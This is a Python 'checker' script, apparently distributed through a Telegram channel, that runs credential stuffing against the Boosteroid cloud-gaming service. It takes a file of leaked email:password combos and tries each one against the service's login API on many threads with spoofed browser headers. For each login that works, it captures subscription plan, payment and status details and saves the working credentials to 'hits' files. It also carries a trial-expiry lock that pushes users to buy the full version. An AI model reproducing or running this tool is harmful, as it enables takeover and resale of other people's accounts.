#Owner : @pypkg
#Channel : https://t.me/+zZUKD1RHroA5ODc8
#Chat : https://t.me/pyabrodies


import sys
from datetime import datetime
import requests
import json
import time
import threading
import random
import os
import re
from colorama import Fore, Style, init
from datetime import datetime, timedelta
init(True)

class BoosteroidChecker:
    def __init__(self, debug_mode):
        self.debug_mode = debug_mode
        self.session = requests.Session()
        self.trial_start_date = datetime.now()
        self.trial_days = 15
        self.trial_end_date = self.trial_start_date + timedelta(days=self.trial_days)
        
        self.stats = {
            "checked": 0,
            "premium": 0,
            "free": 0,
            "bad": 0,
            "retries": 0,
            "errors": 0,
            "start_time": time.time()
        }
        self.lock = threading.Lock()
        self.running = True

    def check_trial_period(self):
        current_date = datetime.now()
        if current_date > self.trial_end_date:
            print('\n' + Fore.RED + '╔════════════════════════════════════════════════════════════════╗')
            print('║' + Fore.RED + '                    TRIAL PERIOD HAS ENDED!                       ║')
            print('║' + Fore.RED + '                                                              ║')
            print('║' + Fore.RED + '           The free trial period of 15 days has expired.         ║')
            print('║' + Fore.RED + '           Please contact the developer to purchase              ║')
            print('║' + Fore.RED + '                 the full version: https://t.me/+zZUKD1RHroA5ODc8                    ║')
            print('║' + Fore.RED + '                                                              ║')
            print('║' + Fore.RED + '                 Thank you for using our tool!                   ║')
            print('╚════════════════════════════════════════════════════════════════╝' + Style.RESET_ALL)
            return False
        return True

    def debug_print(self, message):
        if self.debug_mode:
            print(message)

    def safe_json(self, resp):
        try:
            return resp.json()
        except Exception:
            return None

    def extract_username(self, raw, j):
        try:
            if isinstance(j, dict):
                if "data" in j and isinstance(j.get("data", {}), dict):
                    user = j.get("data", {}).get("user", {})
                    if isinstance(user, dict) and "username" in user:
                        return user.get("username", "")
                ud = j.get("user_data", {})
                if isinstance(ud, dict) and "username" in ud:
                    return ud.get("username", "")
        except Exception:
            pass
        m = re.search(r'"username":"([^"]+)"', raw)
        if m:
            return m.group(1)
        return ''

    def check_account(self, username, password):
        if not self.check_trial_period():
            return None
        
        self.debug_print(Fore.YELLOW + f'[DEBUG] Checking: {username}')
        
        if '#' in username or '//' in username:
            self.debug_print(Fore.RED + '[DEBUG] Skipping commented line')
            return None
        
        login_url = "https://api.boosteroid.com/login"
        login_data = {
            "email": username.strip(),
            "password": password.strip(),
            "remember": False
        }
        
        login_headers = {
            "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
            "Content-Type": "application/json",
            "Accept": "application/json",
            "Origin": "https://boosteroid.com",
            "Referer": "https://boosteroid.com/",
            "Accept-Language": "en-US,en;q=0.9"
        }
        
        self.debug_print(Fore.CYAN + '[DEBUG] Sending login request...')
        time.sleep(0.5)
        
        login_response = self.session.post(login_url, json=login_data, headers=login_headers, timeout=30)
        self.debug_print(Fore.CYAN + f'[DEBUG] Login Status: {login_response.status_code}')
        
        raw = login_response.text or ''
        j = self.safe_json(login_response)
        
        if "invalid_credentials" in raw or "Invalid credentials" in raw:
            self.debug_print(Fore.RED + '[DEBUG] Invalid credentials')
            with self.lock:
                self.stats["bad"] += 1
                self.stats["checked"] += 1
            return None
        
        if "verify your email" in raw or "email_not_verified" in raw:
            self.debug_print(Fore.RED + '[DEBUG] Email not verified')
            with self.lock:
                self.stats["bad"] += 1
                self.stats["checked"] += 1
            return None
        
        if login_response.status_code == 422:
            self.debug_print(Fore.RED + '[DEBUG] HTTP 422 - Invalid credentials')
            with self.lock:
                self.stats["bad"] += 1
                self.stats["checked"] += 1
            return None
        
        if login_response.status_code != 200:
            self.debug_print(Fore.RED + f'[DEBUG] Login failed - Status: {login_response.status_code}')
            with self.lock:
                self.stats["errors"] += 1
                self.stats["checked"] += 1
            return None
        
        if j and ("access_token" in j or "user" in j or "profile" in j or "success" in j):
            self.debug_print(Fore.GREEN + '[DEBUG] Login SUCCESS - Valid account')
        elif "authenticated" in raw or "success" in raw:
            self.debug_print(Fore.GREEN + '[DEBUG] Login SUCCESS - Valid account (regex match)')
        else:
            self.debug_print(Fore.RED + '[DEBUG] No valid login indicators found')
            with self.lock:
                self.stats["bad"] += 1
                self.stats["checked"] += 1
            return None
        
        access_token = j.get("access_token", "") if j else ""
        account_username = self.extract_username(raw, j)
        self.debug_print(Fore.GREEN + f'[DEBUG] Got username: {account_username}')
        
        if not access_token and not account_username:
            self.debug_print(Fore.RED + '[DEBUG] No access token or username found')
            with self.lock:
                self.stats["bad"] += 1
                self.stats["checked"] += 1
            return None
        
        try:
            subscription_url = "https://api.boosteroid.com/user/subscription"
            auth_header = f'Bearer {access_token}' if access_token else ''
            
            subscription_headers = {
                "Authorization": auth_header,
                "Content-Type": "application/json",
                "Accept": "application/json",
                "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36"
            }
            
            subscription_response = self.session.get(subscription_url, headers=subscription_headers, timeout=30)
            self.debug_print(Fore.CYAN + f'[DEBUG] Subscription Status: {subscription_response.status_code}')
            
            plan = "Unknown"
            amount = "0"
            first_payment = "N/A"
            next_payment = "N/A"
            status = "Inactive"
            is_live = "false"
            canceled_datetime = "Never"
            
            if subscription_response.status_code == 200:
                try:
                    subscription_data = subscription_response.json()
                    if isinstance(subscription_data, list) and len(subscription_data) > 0:
                        sub = subscription_data[0]
                        plan = sub.get("plan_name", sub.get("plan", "Unknown"))
                        amount = str(sub.get("amount", sub.get("price", "0")))
                        status = sub.get("status", "Inactive")
                        is_live = str(sub.get("is_live", False)).lower()
                        
                        first_payment_raw = sub.get("first_payment_date", sub.get("created_at", ""))
                        if first_payment_raw:
                            first_payment = first_payment_raw.replace('T', ' ').split('.')[0]
                        
                        next_payment_raw = sub.get("next_payment_date", sub.get("expires_at", ""))
                        if next_payment_raw:
                            next_payment = next_payment_raw.replace('T', ' ').split('.')[0]
                        
                        canceled_datetime = sub.get("canceled_at", sub.get("cancelled_at", "Never"))
                        if canceled_datetime is None:
                            canceled_datetime = "Active"
                    
                    self.debug_print(Fore.GREEN + f'[DEBUG] Subscription found: {plan} - {status}')
                except Exception as e:
                    self.debug_print(Fore.RED + f'[DEBUG] Subscription parse error: {e}')
            else:
                self.debug_print(Fore.YELLOW + '[DEBUG] No subscription data available')
            
            result = {
                "username": username,
                "password": password,
                "plan": plan,
                "amount": amount,
                "first_payment": first_payment,
                "next_payment": next_payment,
                "status": status,
                "is_live": is_live,
                "canceled_datetime": canceled_datetime,
                "account_username": account_username
            }
            
            self.debug_print(Fore.GREEN + f'[DEBUG] Final result: {result}')
            
            with self.lock:
                self.stats["checked"] += 1
                if plan != "Free" and status == "Active":
                    self.stats["premium"] += 1
                elif plan != "Free":
                    self.stats["free"] += 1
                else:
                    self.stats["free"] += 1
            
            return result
            
        except Exception as e:
            self.debug_print(Fore.RED + f'[DEBUG] General error: {e}')
            with self.lock:
                self.stats["errors"] += 1
                self.stats["checked"] += 1
            return None

    def save_hit(self, account_data, is_free):
        if is_free:
            filename = "boosteroid_free_hits.txt"
        else:
            filename = "Boosteroid_Hits.txt"
        
        with open(filename, 'a', encoding='utf-8') as f:
            line = f'{account_data["username"]}:{account_data["password"]} | '
            line += f'PLAN = {account_data["plan"]} | '
            line += f'Amount = {account_data["amount"]}EUR | '
            line += f'FirstPaymentDatetime = {account_data["first_payment"]} | '
            line += f'NextPaymentDatetime = {account_data["next_payment"]} | '
            line += f'Status = {account_data["status"]} | '
            line += f'IsLive = {account_data["is_live"]} | '
            line += f'CanceledDatetime = {account_data["canceled_datetime"]} | '
            line += f'BY = @pyabrodies\n'
            f.write(line)

    def update_stats(self):
        while self.running:
            time.sleep(2)
            with self.lock:
                elapsed = time.time() - self.stats["start_time"]
                if elapsed > 0:
                    self.stats["cpm"] = int(self.stats["checked"] / elapsed * 60)

    def display_stats(self):
        while self.running:
            time.sleep(0.5)
            os.system('cls' if os.name == 'nt' else 'clear')
            
            if not self.check_trial_period():
                self.running = False
                return
            
            days_remaining = (self.trial_end_date - datetime.now()).days
            
            print(Fore.CYAN + '╔══════════════════════════════════════╗')
            print('║        ' + Fore.YELLOW + 'BOOSTEROID CHECKER' + Fore.CYAN + '            ║')
            print('╠══════════════════════════════════════╣')
            
            checked_display = f'{self.stats.get("checked", 0):<8}'
            cpm_display = f'{self.stats.get("cpm", 0):<6}'
            print(f'║ {Fore.WHITE}Checked: {Fore.GREEN}{checked_display} {Fore.WHITE}CPM: {Fore.CYAN}{cpm_display}{Fore.CYAN} ║')
            
            premium_display = f'{self.stats.get("premium", 0):<9}'
            free_display = f'{self.stats.get("free", 0):<7}'
            print(f'║ {Fore.WHITE}Premium: {Fore.GREEN}{premium_display} {Fore.WHITE}Free: {Fore.BLUE}{free_display}{Fore.CYAN} ║')
            
            bad_display = f'{self.stats.get("bad", 0):<10}'
            retries_display = f'{self.stats.get("retries", 0):<5}'
            print(f'║ {Fore.WHITE}Bad: {Fore.RED}{bad_display} {Fore.WHITE}Retries: {Fore.YELLOW}{retries_display}{Fore.CYAN} ║')
            
            print(f'║ {Fore.WHITE}Made By: {Fore.MAGENTA}@pyabrodies{Fore.CYAN}                ║')
            print('╚══════════════════════════════════════╝')
            print()
            
            if self.stats.get("premium", 0) > 0:
                print(Fore.WHITE + 'Latest results will appear here...')

    def worker(self, accounts):
        for account in accounts:
            if not self.running:
                return
            
            if not self.check_trial_period():
                return
            
            if '#' in account or '//' in account:
                continue
            
            if ':' not in account.strip():
                continue
            
            username, password = account.strip().split(':', 1)
            result = self.check_account(username, password)
            
            if result:
                if result.get("plan") != "Free" and result.get("status") == "Active":
                    print(Fore.GREEN + f'[HIT] {result["username"]} | {result["plan"]} | {result["status"]} | {result["amount"]}EUR')
                    self.save_hit(result, is_free=False)
                elif result.get("plan") != "Free":
                    print(Fore.YELLOW + f'[INACTIVE] {result["username"]} | {result["plan"]} | {result["status"]}')
                    self.save_hit(result, is_free=False)
                else:
                    print(Fore.BLUE + f'[FREE] {result["username"]} | Valid account but no subscription')
                    self.save_hit(result, is_free=True)
            else:
                print(Fore.RED + f'[BAD] {username} | Invalid credentials')

    def start_checking(self, account_file, threads=25):
        if not self.check_trial_period():
            return None
        
        try:
            with open(account_file, 'r', encoding='utf-8') as f:
                accounts = [line.strip() for line in f if line.strip()]
        except Exception:
            print(Fore.RED + 'Error: Could not read account file!')
            return None
        
        if not accounts:
            print(Fore.RED + 'No valid accounts found in file!')
            return None
        
        print(Fore.GREEN + f'Loaded {len(accounts)} accounts')
        print(Fore.YELLOW + f'Starting check with {threads} threads...')
        print(Fore.CYAN + 'Boosteroid Checker - Full Capture')
        time.sleep(2)
        
        stats_thread = threading.Thread(target=self.update_stats)
        display_thread = threading.Thread(target=self.display_stats)
        stats_thread.daemon = True
        display_thread.daemon = True
        stats_thread.start()
        display_thread.start()
        
        accounts_per_thread = len(accounts) // threads
        thread_list = []
        
        for i in range(threads):
            start = i * accounts_per_thread
            if i == threads - 1:
                end = None
            else:
                end = (i + 1) * accounts_per_thread
            
            thread_accounts = accounts[start:end]
            if thread_accounts:
                thread = threading.Thread(target=self.worker, args=(thread_accounts,))
                thread_list.append(thread)
                thread.start()
        
        for thread in thread_list:
            thread.join()
        
        self.running = False
        time.sleep(1)
        
        if self.check_trial_period():
            print('\n' + Fore.CYAN + 'Checking completed!')
            print(Fore.GREEN + f'Premium: {self.stats.get("premium", 0)}')
            print(Fore.BLUE + f'Free: {self.stats.get("free", 0)}')
            print(Fore.RED + f'Bad: {self.stats.get("bad", 0)}')
            print(Fore.YELLOW + f'Retries: {self.stats.get("retries", 0)}')
            print(Fore.CYAN + f'Total checked: {self.stats.get("checked", 0)}')
            print(Fore.WHITE + 'Premium results saved to: Boosteroid_Hits.txt')
            print(Fore.WHITE + 'Free results saved to: boosteroid_free_hits.txt')
            print(Fore.MAGENTA + 'Made by: @pyabrodies')

def main():
    print(Fore.CYAN + 'BOOSTEROID CHECKER - FULL CAPTURE')
    print(Fore.YELLOW + 'Created by: @pyabrodies')
    print(Fore.GREEN + 'Premium & Free Account Checker')
    print()
    
    account_file = input(Fore.WHITE + 'Enter Combo file path: ').strip()
    
    if not os.path.exists(account_file):
        print(Fore.RED + 'File not found!')
        return None
    
    debug_input = input(Fore.WHITE + 'Enable DEBUG MODE? (y/n): ').strip().lower()
    debug_mode = debug_input == 'y'
    
    try:
        threads = int(input(Fore.WHITE + 'Enter number of threads (1-25): ') or '25')
    except Exception:
        threads = 25
    
    checker = BoosteroidChecker(debug_mode)
    checker.start_checking(account_file, threads)

if __name__ == "__main__":
    main()
